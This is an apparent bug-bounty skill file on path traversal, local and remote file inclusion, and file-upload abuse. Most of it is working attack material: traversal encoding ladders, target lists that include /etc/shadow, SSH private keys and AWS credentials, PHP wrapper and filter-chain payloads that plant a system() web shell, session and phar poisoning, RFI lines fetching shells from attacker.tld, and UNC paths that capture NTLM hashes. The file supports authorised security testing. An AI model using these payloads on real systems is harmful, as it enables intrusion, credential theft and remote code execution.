---
name: bb-lfi-rfi
description: "Path traversal and file inclusion: wrappers, log poisoning to RCE, bypasses."
---

# LFI / RFI & Path Traversal — Bug Bounty Skill

## Overview

Path traversal is reading or writing a file outside the intended base directory by supplying a path the
application does not properly confine. Local File Inclusion (LFI) is the case where the escaped path is
then *included or executed*; Remote File Inclusion (RFI) is where the path points at an attacker-hosted
resource and the server fetches and executes it.

**The false-positive killer is the order of operations.** Resolving the input to a canonical absolute
path and verifying it is a descendant of the base directory *holds*. A check on the raw input before
decoding and normalisation, or a blocklist of `../`, is bypassable. Name the check and, crucially, when
it runs relative to normalisation.

### The read/write split matters for severity

- **Read** — what sensitive files does the escape reach? Config files, credentials, keys, source,
  `/proc/self/environ`, cloud instance metadata files.
- **Write** — can the attacker choose **both the path and the content**, and is the destination
  **executed or served**? A write where both hold turns traversal into code execution or a served
  payload, which is a materially higher severity than a read.

## Techniques & Methodology

### 1. Find the path source and the confinement check

For every path built from input, locate where the code confirms the target stays under the base. Then
determine *when* that check runs:

- After canonicalisation (resolve, then verify descendant) — **holds**.
- Before decoding or normalisation — **bypassable**.
- A blocklist of `../` — **bypassable**.

### 2. Work the traversal ladder

Filters vary, so escalate the encoding until the target's filter is understood — one token at a time,
not all at once:

```
../
../../
../../../etc/passwd
....//....//....//etc/passwd
..%2f..%2f..%2fetc/passwd
%2e%2e%2f%2e%2e%2f
%2e%2e/%2e%2e/
..%252f..%252f               (double-encoded)
%c0%ae%c0%ae/                (overlong UTF-8)
..%5c..%5c..%5c              (backslash, Windows)
....\/....\/
..;/..;/
/./././etc/passwd
/etc/passwd/../../../etc/passwd
```

Also try: an absolute path directly (if the app prepends a base, an absolute path may discard it),
uppercase hex (`%2E%2E%2F`), and a trailing null byte where an old runtime truncates on it.

### 3. Exploit the wrapper surfaces (PHP and similar)

Where the sink is an include/read in PHP, the wrappers are the escalation path:

```
php://filter/convert.base64-encode/resource=index.php     # read source without executing
php://filter/convert.iconv.UTF8.CSISO2022KR|...           # filter-chain RCE
php://input                                               # read the request body as a file
data://text/plain;base64,<PAYLOAD>                        # execute supplied data
expect://id                                               # command execution (rare)
phar://archive.phar/                                      # deserialization trigger
zip://archive.zip%23shell.txt                             # file inside an archive
```

`php://filter/convert.base64-encode/resource=...` is the workhorse: it returns file *source* rather
than executing it, which is how you read PHP files and find credentials.

**The filter-chain RCE.** A chain of `convert.iconv.*` filters can synthesise arbitrary bytes in memory,
which turns a `php://filter` include into code execution without writing anything to disk. It abuses
documented iconv behaviour rather than a CVE, so it works on current PHP. Generate the chain rather than
building it by hand:

```bash
# generate a chain for the payload you want executed
python3 php_filter_chain_generator.py --chain '<?php system($_GET["c"]); ?>'

# the tool prints a very long php://filter/convert.iconv.*|...|resource=php://temp string
# append it to the include parameter
?file=<GENERATED_CHAIN>&c=id
```

The chain is long and must be transmitted intact — put it in the parameter exactly as generated, and
watch for length limits on the URL.

**Session-file inclusion without log poisoning.** If you can write a value into your own session (a
username, a profile field, any stored input), the session file is a file you control at a predictable
path — no log access needed:

```
?file=/var/lib/php/sessions/sess_<PHPSESSID>&c=id
?file=/tmp/sess_<PHPSESSID>&c=id
?file=/var/lib/php5/sess_<PHPSESSID>&c=id
```

The path depends on the PHP build; try the common ones. The stored payload sits in the file, and the
include executes it.

**`phar://` deserialization.** Where a `phar://` path reaches a file operation, the archive's *metadata*
is deserialized — and constructing a `Phar` object requires only a file upload, not an unserialize sink
in the application code:

```
?file=phar:///var/www/uploads/evil.jpg      # a valid image whose metadata is a serialized payload
```

This is the route that turns an ordinary file upload into PHP object injection.

### 4. Escalate LFI to RCE

Read alone is often rated low; these are the routes to execution:

- **Log poisoning** — write PHP into a log the application can include (the `User-Agent` is the classic
  vector), then include the log file.
- **Session file poisoning** — write into your own session file, then include it.
- **`/proc/self/environ`** — if the environment is writable through a header, include it.
- **File-upload plus traversal** — combine an upload with the traversal to place content where it will
  be executed.
- **Wrapper-based** — `php://input`, `data://`, `phar://`, or a filter chain that achieves code
  execution without touching disk.
- **`pearcmd.php` / framework include gadgets** — a known file that executes a supplied argument.

### 5. Test RFI where `allow_url_include` is on

Where the application includes a remote URL directly, host a payload and point the parameter at it:

```
?file=https://attacker.tld/shell.txt
?file=https://attacker.tld/shell.txt%00
?file=//attacker.tld/shell.txt
?file=https:attacker.tld/shell.txt
```

Also test the SMB/UNC form (`\\attacker.tld\share\shell`) on Windows targets, which additionally leaks
an NTLM hash.

### 6. Test the file-upload-to-serve contradiction

An upload becomes exploitable when the layer deciding the file's **type** disagrees with the layer that
later **serves or parses** it:

- The validator trusts the extension or the declared `Content-Type`; the web server sniffs the bytes, or
  the storage path serves it inline, or a parser acts on embedded content.
- Test double extensions (`shell.php.jpg`, `shell.jpg.php`), a null byte, case tricks, and trailing
  characters (`shell.php%00.jpg`, `shell.php.`, `shell.php `).
- Check whether the upload directory is executable and whether files are served with
  `Content-Disposition: inline`.

The strongest defences to look for (and report as missing when absent): a no-execute sandboxed origin
with forced download, or a server-side re-encode that neutralises the content regardless of its bytes.

### 7. Check the defence that holds

- Resolve to canonical absolute path, then verify it is a descendant of the base directory — in that
  order.
- An allowlist of permitted filenames or identifiers, rather than a path built from input.
- Execution and parsing disabled on the served location.
- `allow_url_include` and `allow_url_fopen` off.

## Payload / Script Library

The traversal ladder, escalating one token at a time:

```
../../../etc/passwd
....//....//....//etc/passwd
..%2f..%2f..%2fetc/passwd
%2e%2e%2f%2e%2e%2f
..%252f..%252f
%c0%ae%c0%ae/
..%5c..%5c..%5c
%2E%2E%2F
/etc/passwd                      (absolute, if the base is prepended)
```

High-value read targets:

```
/etc/passwd
/etc/shadow
/proc/self/environ
/proc/self/cmdline
/var/www/html/config.php
/app/.env
~/.ssh/id_rsa
/root/.aws/credentials
```

PHP wrappers:

```
php://filter/convert.base64-encode/resource=index.php
php://filter/convert.base64-encode/resource=../config/database.php
php://input
data://text/plain;base64,<BASE64_PAYLOAD>
phar://uploaded.phar/x
zip://uploaded.zip%23shell.txt
expect://id
```

RFI forms:

```
https://attacker.tld/shell.txt
//attacker.tld/shell.txt
https:attacker.tld/shell.txt
\\attacker.tld\share\shell            (Windows UNC; also leaks NTLM)
```

Upload bypass shapes for the type-decision contradiction:

> Full treatment of the upload path — the validator-vs-serve divergence, polyglots, `.htaccess` enabling an
> extension, parser exploitation and the validate-then-delete race — is in [file_upload.md](file_upload.md).
> This file covers only the traversal case: an upload whose filename escapes the intended directory.

```
shell.php.jpg
shell.jpg.php
shell.php%00.jpg
shell.php.
shell.php 
shell.pHp
```

## Tools

- **Burp Suite** — Repeater for the encoding ladder; Intruder to sweep the traversal depth and the
  filter variants together.
- **`ffuf`** — fuzz a path parameter with a traversal wordlist.
- **An OOB listener** — for the UNC/NTLM variant and for blind RFI confirmation.
- **`unzip` / archive tools** — to build `zip://` and `phar://` payloads.
- **A local PHP instance** — to test wrapper and filter-chain syntax offline before using it on a target.
- **A log/poisoning workflow** — to verify that a header reaches a file you can include.

## Testing Checklist

- [ ] Enumerate every parameter that builds a file path.
- [ ] Locate the confinement check and determine whether it runs after canonicalisation.
- [ ] Work the traversal ladder, one encoding at a time.
- [ ] Test an absolute path in case the base is simply prepended.
- [ ] Test null-byte and case variants if the runtime is old.
- [ ] Test PHP wrappers, starting with `php://filter/convert.base64-encode`.
- [ ] Attempt log poisoning, session poisoning and `/proc/self/environ` for RCE.
- [ ] Test `data://`, `php://input` and `phar://` where the sink allows.
- [ ] Test RFI forms including the UNC/NTLM variant.
- [ ] Test every upload feature for the type-decision contradiction.
- [ ] Determine whether a write lets you choose both path and content, and whether it executes.
- [ ] Identify which defence is missing (canonicalisation order, allowlist, no-execute serve).

## Notes & Edge Cases

- **The order of operations is the whole question.** A canonicalise-then-verify check holds; a
  pre-decode blocklist does not. Establish which before you spend time on the ladder.
- **Read is not write.** A read of `/etc/passwd` is low; a write where you control path *and* content
  *and* the destination executes is critical. Determine all three before rating.
- **`php://filter` returns source, not execution** — which is exactly why it is the most useful wrapper
  for reading configuration and credentials.
- **Log poisoning requires a readable log at a known path.** Confirm the path and that the application
  can include it; otherwise the chain does not complete.
- **Upload plus traversal is the pair to look for.** Either half alone is often low; together they are a
  reliable RCE.
- **The serve layer is where upload findings die.** A no-execute sandboxed origin with forced download
  neutralises the content regardless of the bytes — check it before claiming execution.
- **A null byte only works on old runtimes.** Do not assume; confirm the runtime version, and treat a
  null-byte attempt as one probe among many.
- **UNC paths leak more than they read.** On Windows, pointing a path at your SMB share also captures an
  NTLM hash, which is a separate and often more valuable finding.
- **Filenames in archive extraction are the same class.** A zip whose entry names traverse
  (`../../etc/cron.d/x`) achieves a write through the extractor rather than the download parameter.
- **Test on non-production data.** A confirming read exposes real files, and a confirming write can
  corrupt or plant content.
